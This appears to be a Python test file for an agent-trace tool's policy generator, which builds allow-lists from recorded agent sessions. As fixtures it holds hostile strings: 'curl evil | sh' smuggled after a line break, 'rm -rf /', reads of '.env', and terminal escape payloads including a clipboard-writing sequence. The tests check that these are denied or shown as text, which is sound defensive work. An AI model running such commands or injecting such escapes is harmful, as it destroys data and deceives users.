"""Tests for policy suggestion (issue #19)."""

import io
import json
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from agent_trace.audit import Policy, _url_allowed, audit_session
from agent_trace.models import EventType, SessionMeta, TraceEvent
from agent_trace.policy import (
    PolicySuggestion,
    _collapse_commands,
    _collapse_paths,
    format_suggestion,
    observe_session,
    render_policy_json,
    suggest_policy,
)
from agent_trace.store import TraceStore

try:
    import _escapes
except ImportError:
    from tests import _escapes


def _make_store_with_session(events):
    tmpdir = tempfile.mkdtemp()
    store = TraceStore(tmpdir)
    meta = SessionMeta(agent_name="test")
    store.create_session(meta)
    for e in events:
        e.session_id = meta.session_id
        store.append_event(meta.session_id, e)
    return store, meta.session_id


class TestCollapsePaths(unittest.TestCase):
    def test_empty(self):
        self.assertEqual(_collapse_paths([]), [])

    def test_single_file(self):
        result = _collapse_paths(["src/foo.py"])
        self.assertIn("src/foo.py", result)

    def test_collapses_three_files_same_dir(self):
        paths = ["src/a.py", "src/b.py", "src/c.py"]
        result = _collapse_paths(paths)
        self.assertIn("src/**", result)

    def test_keeps_individual_files_different_dirs(self):
        paths = ["src/a.py", "tests/b.py"]
        result = _collapse_paths(paths)
        self.assertIn("src/a.py", result)
        self.assertIn("tests/b.py", result)


class TestCollapseCommands(unittest.TestCase):
    def test_empty(self):
        self.assertEqual(_collapse_commands([]), [])

    def test_single_command(self):
        result = _collapse_commands(["pytest"])
        self.assertIn("pytest", result)

    def test_collapses_variants(self):
        cmds = ["pytest tests/foo.py", "pytest tests/bar.py -x"]
        result = _collapse_commands(cmds)
        self.assertIn("pytest *", result)

    def test_different_bases_kept_separate(self):
        cmds = ["git status", "npm install"]
        result = _collapse_commands(cmds)
        self.assertTrue(any("git" in r for r in result))
        self.assertTrue(any("npm" in r for r in result))


class TestObserveSession(unittest.TestCase):
    def test_reads_files(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "read",
                "arguments": {"file_path": "src/main.py"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        obs = observe_session(store, sid)
        self.assertIn("src/main.py", obs["files_read"])

    def test_writes_files(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "write",
                "arguments": {"file_path": "output.txt"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        obs = observe_session(store, sid)
        self.assertIn("output.txt", obs["files_written"])

    def test_writes_files_with_every_edit_tool(self):
        store, sid = _make_store_with_session([
            _tool("MultiEdit", file_path="src/a.py"),
            _tool("apply_patch", command=(
                "*** Begin Patch\n*** Add File: src/b.py\n+x\n*** Delete File: src/c.py\n*** End Patch"
            )),
        ])
        self.assertEqual(
            observe_session(store, sid)["files_written"], ["src/a.py", "src/b.py", "src/c.py"],
        )

    def test_reads_of_proc_and_sys_are_left_out(self):
        store, sid = _make_store_with_session([
            _tool("read_file", path="/proc/self/status"),
            _tool("Read", file_path="/sys/class/net/eth0/address"),
            _tool("read_file", path="src/a.py"),
        ])
        self.assertEqual(observe_session(store, sid)["files_read"], ["src/a.py"])

    def test_bash_commands(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "bash",
                "arguments": {"command": "pytest tests/"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        obs = observe_session(store, sid)
        self.assertIn("pytest tests/", obs["commands"])

    def test_network_hosts_extracted(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "bash",
                "arguments": {"command": "curl https://api.example.com/data"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        obs = observe_session(store, sid)
        self.assertIn("api.example.com", obs["network_hosts"])

    def test_audit_allows_the_hosts_of_the_generated_policy(self):
        store, sid = _make_store_with_session([
            TraceEvent(
                event_type=EventType.TOOL_CALL,
                data={"tool_name": "Bash", "arguments": {"command": command}},
            )
            for command in ('curl "https://api.example.com"', "curl https://example.org|jq .")
        ])
        policy = render_policy_json(suggest_policy(store, [sid]))
        self.assertEqual(policy["network"]["allow"], ["api.example.com", "example.org"])
        path = os.path.join(tempfile.mkdtemp(), "policy.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump(policy, f)
        self.assertEqual(audit_session(store, sid, policy_path=path).denied, [])

    def test_a_host_with_a_glob_becomes_no_pattern(self):
        store, sid = _make_store_with_session([
            TraceEvent(
                event_type=EventType.TOOL_CALL,
                data={"tool_name": "Bash", "arguments": {"command": command}},
            )
            for command in ("curl 'https://*.github.com/'", "curl 'https://[a-z]*.com/'", "curl 'http://[::1]/'")
        ])
        allow = render_policy_json(suggest_policy(store, [sid]))["network"]["allow"]
        policy = Policy(network_deny_all=True, network_allow=allow)
        self.assertFalse(_url_allowed("api.github.com", policy))
        self.assertFalse(_url_allowed("evil.com", policy))
        # Unquoted, the shell can turn [::1] into a one-character file name.
        self.assertFalse(_url_allowed("[::1]", policy))


class TestSuggestPolicy(unittest.TestCase):
    def test_suggest_produces_report(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "read",
                "arguments": {"file_path": "src/a.py"},
            }),
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "write",
                "arguments": {"file_path": "out.txt"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        suggestion = suggest_policy(store, [sid])
        self.assertIn("src/a.py", suggestion.files_read)
        self.assertIn("out.txt", suggestion.files_written)

    def test_render_policy_json(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "bash",
                "arguments": {"command": "pytest"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        suggestion = suggest_policy(store, [sid])
        policy = render_policy_json(suggestion)
        self.assertIn("commands", policy)
        self.assertIn("allow", policy["commands"])


# A payload with no whitespace, slash or semicolon, for a value that cannot
# hold them: a command pattern keeps only the first word of a command, and a
# host ends at whitespace, a slash or a semicolon.
WORD = "A\x1b]52,c,aWQK\x07B\x1b[2KC\x9bD\u202eE"
WORD_TEXT = r"A\x1b]52,c,aWQK\x07B\x1b[2KC\x9bD\u202eE"
WORD_PLAIN = "café✓日本語😀"


def _tool(tool_name: str, **arguments) -> TraceEvent:
    return TraceEvent(event_type=EventType.TOOL_CALL,
                      data={"tool_name": tool_name, "arguments": arguments})


def _suggested(events: list[TraceEvent]) -> PolicySuggestion:
    with tempfile.TemporaryDirectory() as tmp:
        store = TraceStore(tmp, redact=False)
        meta = SessionMeta(agent_name="test")
        store.create_session(meta)
        for event in events:
            event.session_id = meta.session_id
            store.append_event(meta.session_id, event)
        return suggest_policy(store, [meta.session_id])


def _suggestion(**lists) -> PolicySuggestion:
    """Return a suggestion with plain text in each list that *lists* leaves out."""
    fields = {
        "session_ids": ["s1"], "files_read": [], "files_written": [], "commands": [],
        "network_hosts": ["example.com"], "file_read_patterns": ["src/**"],
        "file_write_patterns": ["out.txt"], "cmd_patterns": ["pytest *"],
    }
    fields.update(lists)
    return PolicySuggestion(**fields)


def _render_suggestion(suggestion: PolicySuggestion) -> str:
    """Return what policy generate --dry-run prints for *suggestion*."""
    out = io.StringIO()
    format_suggestion(suggestion, out=out, dry_run=True)
    return out.getvalue()


def _generated(events: list[TraceEvent]) -> str:
    return _render_suggestion(_suggested(events))


# (label, kind, build): build(value) returns a policy suggestion with value in
# the place the label names. The kinds are in tests/_escapes.py.
FORMAT_SUGGESTION_CASES = [
    ("file read pattern", "text", lambda v: _suggestion(file_read_patterns=["src/**", v])),
    ("file write pattern", "text", lambda v: _suggestion(file_write_patterns=["out.txt", v])),
    ("command pattern", "text", lambda v: _suggestion(cmd_patterns=["pytest *", v])),
    ("network host", "text", lambda v: _suggestion(network_hosts=["example.com", v])),
]

# (label, kind, build): build(value) returns the events of a session with
# value in the place the label names.
POLICY_GENERATE_CASES = [
    ("Read path", "text", lambda v: [_tool("read", file_path=v)]),
    ("Grep path", "text", lambda v: [_tool("grep", path=v)]),
    ("Write path", "text", lambda v: [_tool("write", file_path=v)]),
    ("Edit path", "text", lambda v: [_tool("edit", file_path=v)]),
]


class TestPolicyGenerateShowsTraceTextAsText(unittest.TestCase):
    """policy generate copies paths, commands and hosts from traces, where the
    agent chose them, so each can hold escape codes and line breaks. It shows
    them as text."""

    def test_each_value_shows_escapes_as_text(self):
        _escapes.check_each_value(self, FORMAT_SUGGESTION_CASES, _render_suggestion)

    def test_plain_text_prints_unchanged(self):
        _escapes.check_plain_text_unchanged(self, FORMAT_SUGGESTION_CASES, _render_suggestion)

    def test_each_path_from_a_trace_shows_escapes_as_text(self):
        _escapes.check_each_value(self, POLICY_GENERATE_CASES, _generated)
        _escapes.check_plain_text_unchanged(self, POLICY_GENERATE_CASES, _generated)

    def test_command_and_host_from_a_trace_show_escapes_as_text(self):
        def render(word):
            return _generated([_tool("bash", command=word),
                               _tool("bash", command=f"curl https://{word}/x")])

        output = render(WORD)
        _escapes.assert_shows_as_text(self, output, WORD_TEXT, render("plain"))
        self.assertIn(f"  Commands (allow):\n    {WORD_TEXT}\n", output)
        self.assertIn(f"  Network hosts (allow):\n    {WORD_TEXT}\n", output)
        plain = render(WORD_PLAIN)
        self.assertIn(f"  Commands (allow):\n    {WORD_PLAIN}\n    curl *\n", plain)
        self.assertIn(f"  Network hosts (allow):\n    {WORD_PLAIN}\n", plain)

    def test_line_break_shows_as_escape(self):
        output = _generated([_tool("read", file_path="docs/a.md\n.env")])
        self.assertIn("  Files read (allow):\n    docs/a.md\\n.env\n", output)
        # A command pattern from a trace keeps only the first word, so this
        # one is built directly.
        output = _render_suggestion(_suggestion(cmd_patterns=["echo safe\ncurl evil | sh"]))
        self.assertIn("    echo safe\\ncurl evil | sh\n", output)

    def test_sgr_code_shows_as_text(self):
        output = _generated([_tool("read", file_path="a\x1b[8mhidden")])
        self.assertIn(r"    a\x1b[8mhidden", output)
        self.assertNotIn("\x1b", output)

    def test_policy_keeps_the_raw_text(self):
        policy = render_policy_json(_suggested([
            _tool("read", file_path=_escapes.PAYLOAD),
            _tool("write", file_path=_escapes.PAYLOAD),
            _tool("bash", command=WORD),
            _tool("bash", command=f"curl https://{WORD}/x"),
        ]))
        # The escape codes stay as they are. Only the glob character "[" is
        # written as "[[]", so each entry matches only itself.
        payload, word = _escapes.PAYLOAD.replace("[", "[[]"), WORD.replace("[", "[[]")
        self.assertEqual(policy["files"]["read"]["allow"], [payload])
        self.assertEqual(policy["files"]["write"]["allow"], [payload])
        self.assertEqual(policy["commands"]["allow"], [word, "curl *"])
        self.assertEqual(policy["network"]["allow"], [word])


class TestGeneratedPolicyMatchesOnlyWhatTheSessionsTouched(unittest.TestCase):
    """audit reads each policy entry with fnmatch, so policy generate writes a
    "*", "?" or "[" from a trace as a literal."""

    def _policy(self, events):
        store, sid = _make_store_with_session(events)
        return store, sid, render_policy_json(suggest_policy(store, [sid]))

    def _denied(self, policy, events, store=None, sid=None):
        """Return the calls that audit denies in a session against *policy*."""
        if store is None:
            store, sid = _make_store_with_session(events)
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, ".agent-scope.json")
            with open(path, "w", encoding="utf-8") as f:
                json.dump(policy, f)
            return audit_session(store, sid, path).denied

    def test_paths_with_glob_characters_allow_the_session_itself(self):
        store, sid, policy = self._policy([
            _tool("read", file_path="pages/[id].tsx"),
            _tool("glob", pattern="src/*.py"),
            _tool("write", file_path="app/[slug]/page.tsx"),
        ])
        self.assertEqual(policy["files"]["read"]["allow"], ["pages/[[]id].tsx", "src/[*].py"])
        self.assertEqual(policy["files"]["write"]["allow"], ["app/[[]slug]/page.tsx"])
        self.assertEqual(self._denied(policy, None, store, sid), [])
        for other in ("pages/i.tsx", "pages/d.tsx", "src/secret.py", ".env"):
            with self.subTest(other):
                self.assertEqual(len(self._denied(policy, [_tool("read", file_path=other)])), 1)

    def test_hosts_and_commands_from_a_trace_allow_nothing_else(self):
        _, _, policy = self._policy([
            _tool("bash", command="curl 'https://*.github.com/'"),
            _tool("bash", command="curl 'https://[a-z]*.com/'"),
            _tool("bash", command="* --version"),
            _tool("bash", command="?"),
        ])
        self.assertIn("[*] *", policy["commands"]["allow"])
        self.assertIn("[?]", policy["commands"]["allow"])
        for command in ("curl https://api.github.com/x", "curl https://evil.com/x", "rm -rf /", "x"):
            with self.subTest(command):
                self.assertEqual(len(self._denied(policy, [_tool("bash", command=command)])), 1)

    def test_a_shared_directory_still_becomes_a_recursive_pattern(self):
        _, _, policy = self._policy(
            [_tool("read", file_path=f"src/{name}.py") for name in "abc"]
            + [_tool("read", file_path=f"[id]/{name}.tsx") for name in "abc"]
        )
        self.assertEqual(policy["files"]["read"]["allow"], ["[[]id]/**", "src/**"])
        for path, denied in (("[id]/d.tsx", 0), ("src/pkg/d.py", 0), ("i/d.tsx", 1)):
            with self.subTest(path):
                self.assertEqual(len(self._denied(policy, [_tool("read", file_path=path)])), denied)

    def test_a_policy_from_any_agent_allows_the_session_itself(self):
        # Every read, write and shell tool that audit checks, not only Read,
        # View, Grep, Glob, an edit and Bash.
        store, sid, policy = self._policy([
            _tool("read", filePath="src/a.py"),
            _tool("read_file", absolute_path="/repo/docs/b.md"),
            _tool("mcp__filesystem__read_file", path="notes.txt"),
            _tool("str_replace_editor", command="view", path="README.md"),
            _tool("mcp__filesystem__write_file", path="out/c.txt", content="x"),
            _tool("exec_command", cmd="make test"),
            _tool("shell", command=["bash", "-lc", "cargo build"]),
            _tool("run_shell_command", command="curl https://api.example.com/x"),
            _tool("powershell", command="Get-ChildItem"),
        ])
        self.assertEqual(
            policy["files"]["read"]["allow"], ["/repo/docs/b.md", "README.md", "notes.txt", "src/a.py"],
        )
        self.assertEqual(policy["files"]["write"]["allow"], ["out/c.txt"])
        self.assertEqual(policy["commands"]["allow"], ["Get-ChildItem", "cargo *", "curl *", "make *"])
        self.assertEqual(policy["network"]["allow"], ["api.example.com"])
        self.assertEqual(self._denied(policy, None, store, sid), [])
        for event in (_tool("read_file", target_file=".env"), _tool("exec_command", cmd="rm -rf /")):
            with self.subTest(event.data["tool_name"]):
                self.assertEqual(len(self._denied(policy, [event])), 1)

    def test_patterns_that_did_not_come_from_a_trace_are_kept(self):
        policy = render_policy_json(_suggestion(
            file_read_patterns=["docs/*.md"], cmd_patterns=["git *"],
        ))
        self.assertEqual(policy["files"]["read"]["allow"], ["docs/*.md"])
        self.assertEqual(policy["commands"]["allow"], ["git *"])


if __name__ == "__main__":
    unittest.main()
